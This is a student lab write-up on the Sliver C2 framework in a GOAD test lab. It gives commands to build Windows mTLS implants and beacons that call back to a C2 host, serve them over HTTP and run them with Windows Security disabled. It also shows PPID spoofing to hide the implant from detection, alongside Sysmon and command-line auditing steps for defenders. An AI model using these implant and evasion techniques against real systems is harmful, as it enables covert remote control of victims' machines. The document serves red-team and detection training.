## Working with Sliver
## Starting Sliver
* Install Sliver with `sudo apt install sliver` on your Kali box
* Start Sliver with `sliver-server` 
### Deliverable 1.1
* The protocol being used is GRPC and the port it is running on is 31337
* gRPC is a modern open source high performance Remote Procedure Call (RPC) framework that can run in any environment. It can efficiently connect services in and across data centers with pluggable support for load balancing, tracing, health checking and authentication. It is also applicable in last mile of distributed computing to connect devices, mobile applications and browsers to backend services.
  * Source: https://grpc.io/
* ![{8F339BF3-7797-40F2-8800-93D36B4D81C0}](https://github.com/user-attachments/assets/e0e879c6-ed29-411a-b8cb-7e7aa8acb49b)
## New Client
```
new-operator -n erik -l 192.168.56.50
```
## Creating and Using Implants
```
profiles new --mtls 192.168.56.50 --format exe --os windows --arch amd64 windows-session
```
* Breakdown of the options:
  * new: to tell Sliver we want to create a new profile
  * mtls: the type of communication channel to be used
  * format: the type of implant
  * os: the targeted operating system
  * arch: the architecture used by our targeted system
  * windows-session: the name of our new profile (it could be anything of your choice)
```
profiles new beacon --mtls 192.168.56.50 --format exe --seconds 5 --jitter 3 --os windows --arch amd64 windows-beacon
```
* Breakdown of the new options:
  * seconds: duration to connect back to the C2
  * jitter: randomize the call back to home
  * windows-beacon: the name used for this profile (it could be anything of your choice)
### Deliverable 2.1
* ![{605F3FA5-F917-456D-A452-AC8B1B00EED1}](https://github.com/user-attachments/assets/2fc4abc0-6f7f-46ec-9ea6-9427b41f3af0)
## Generating Implants & Starting a Web Server
```
profiles generate --save ~/Public/imp1.exe windows-session
```
* ![{CD4E6657-0EFA-43E6-B071-8E27630FF4DB}](https://github.com/user-attachments/assets/a952da7b-0f40-4f16-9ce9-db8a15b0d8cb)
```
profiles generate --save ~/Public/beacon1.exe windows-beacon
```
* ![{D65C92ED-9B1B-467E-95B8-7F57902B3396}](https://github.com/user-attachments/assets/e1bbed77-167d-43f4-8140-10c740c1cc92)
### Deliverable 2.2
* ![{38D0AF31-7740-4C25-8143-0600289E1D72}](https://github.com/user-attachments/assets/a1d2f6f9-73d5-4620-84b3-bbbf81c5d62d)
```
sudo python3 -m http.server 80
sudo mkdir /var/www/html/files
sudo cp ~/Public/*.exe /var/www/html/files
sudo chmod -R 755 /var/www/html/files/
ls -lha /var/www/html/files/
```
## Playing the Victim
* Turn off Windows Security on the GOAD-DC01 VM and download and run the implant from the web server hosted on the Kali box. This will create a session with the Sliver Server.
* ![{D93EDAE0-7C8C-4BBB-A101-A17530FBE9A6}](https://github.com/user-attachments/assets/db95fa57-ec8e-4331-9b8a-4203e024ed3c)
* ![{B18A71FB-D637-4CC8-8E93-AC5BC0EE9D5E}](https://github.com/user-attachments/assets/f3a58d98-706b-4334-9288-038f1d08f32c)
## Interacting with Our Sessions
* Activate the MTLS Listener with the Sliver command `mtls`
* Use the `sessions` command to list the sessions available and use `use <session-id>` to start a shell using that session
### Deliverable 3.1
* ![{3C823312-657F-4679-B95E-1700C9F165FC}](https://github.com/user-attachments/assets/1590b47b-4694-4bc3-be0d-e84bb1cb9756)
## PPID Spoofing
* On Sliver, use the `ps` command to locate `explorer.exe`. We are going to find its PID and spoof it so that the process we execute appears to have explorer.exe as its Parent Process, rather than our implant. We want our implant to go unnoticed, and if our implant starts running different applications, that will raise suspicion. 
  * ![{1702ED49-E5A3-4CAD-8DAA-36C5D0FCDC14}](https://github.com/user-attachments/assets/4d7d1ca9-59ec-4995-9b96-505f0a0516ab)
  * ![{F30E437E-0647-4564-9C09-3E10082AA695}](https://github.com/user-attachments/assets/e167a5f8-cef5-420c-834e-3cc8747f7b75)
* Also we have to edit our Sysmon configuration to ignore ProcessExplorer. This will prevent a flood of Sysmon events related to ProcessExplorer.
  * ![{467938E4-7FFC-4827-8F46-CD8DF8F6FA33}](https://github.com/user-attachments/assets/3e607fc7-5c18-449a-895e-ebfc5c82b75f)
  * ![{3A9F551F-77DD-401C-A8E1-154C9CA24249}](https://github.com/user-attachments/assets/30035202-0946-489b-8273-fa11461ed0f3)
### Deliverable 4.1
* ![{1350D7EB-4516-4390-8E75-D3CA5B796384}](https://github.com/user-attachments/assets/afd73a57-a834-447a-b36c-cc004a3267c6)
* **Note:** The CurrentDirectory field is not normal. If the process was not suspicious, the directory would be `C:\Windows\System32`. Currently `mspaint.exe` is running from the same location that our implant 
  * ![{F9B5B7DB-4345-41F6-8087-4A5D1556B42F}](https://github.com/user-attachments/assets/9840a777-a2f0-451d-beba-e25207a9ae1e)

* Update the `sysmonconfig.xml` to include Process Creation events coming from `svchost.exe`
  * ![{0CFBED04-0B6C-4F9A-9CDB-BEC6EED3ACE7}](https://github.com/user-attachments/assets/9a75d6e6-1a69-436b-b9fb-1b7022b48f86)

* Spoof the PID of an `svchost.exe` process that is running from the SAME session as the current user. In this situation we are in Session 1, so the available PIDs to use are 1616 and 3752.
  * ![{56EE4A24-6693-4B99-9549-994CD73332E1}](https://github.com/user-attachments/assets/bce9caaa-96c9-4935-89dd-98c029a8844b)
### Deliverable 4.2
  * ![{4315D24B-52D6-453B-9F6F-55AFE902C612}](https://github.com/user-attachments/assets/e9a9a6e1-606f-4321-9912-054cd3d6cadf)
* Use Sliver to spoof a PPID and run cmd.exe:
  * ![{DCAA71EB-E54A-4FD8-8B6E-6C359BD7D25D}](https://github.com/user-attachments/assets/6d324028-9d2b-40eb-ae94-8a9397596ce0)
  * ![{488F4712-AD37-4BB9-B486-F62E651C20FD}](https://github.com/user-attachments/assets/12eea794-ab9d-4140-8960-738c69ec444a)
## Enable Command Line Auditing
* Run `cmd.exe` as Administrator and follow the steps in the picture to enable auditing of Process Creation
  * ![{0E43E27A-0DBB-46FE-9D35-773DA946988E}](https://github.com/user-attachments/assets/c6d4b532-c78f-4f6a-8602-779df8e4ca13)
* ![{43C8B6A7-9257-40FA-B044-521A98ACED4E}](https://github.com/user-attachments/assets/ef824951-f382-4688-a4a1-388092a3e5dc)
### Deliverable 5.1
* ![{D345929C-BAB3-4C8B-8D7C-CE80E15E1A9A}](https://github.com/user-attachments/assets/0aff793f-c89d-48a3-937a-91889c50f2b3)
### Deliverable 5.2
* ![{143C233B-FF17-4259-8A3B-7B1B9752C7C2}](https://github.com/user-attachments/assets/ce6278b1-fb5d-4a0a-bf24-ff787a2f0931)
* ![{0450D381-4463-4EC7-9234-0DDFF7115264}](https://github.com/user-attachments/assets/1437ee63-cc49-469f-acde-ba81a9d1af00)




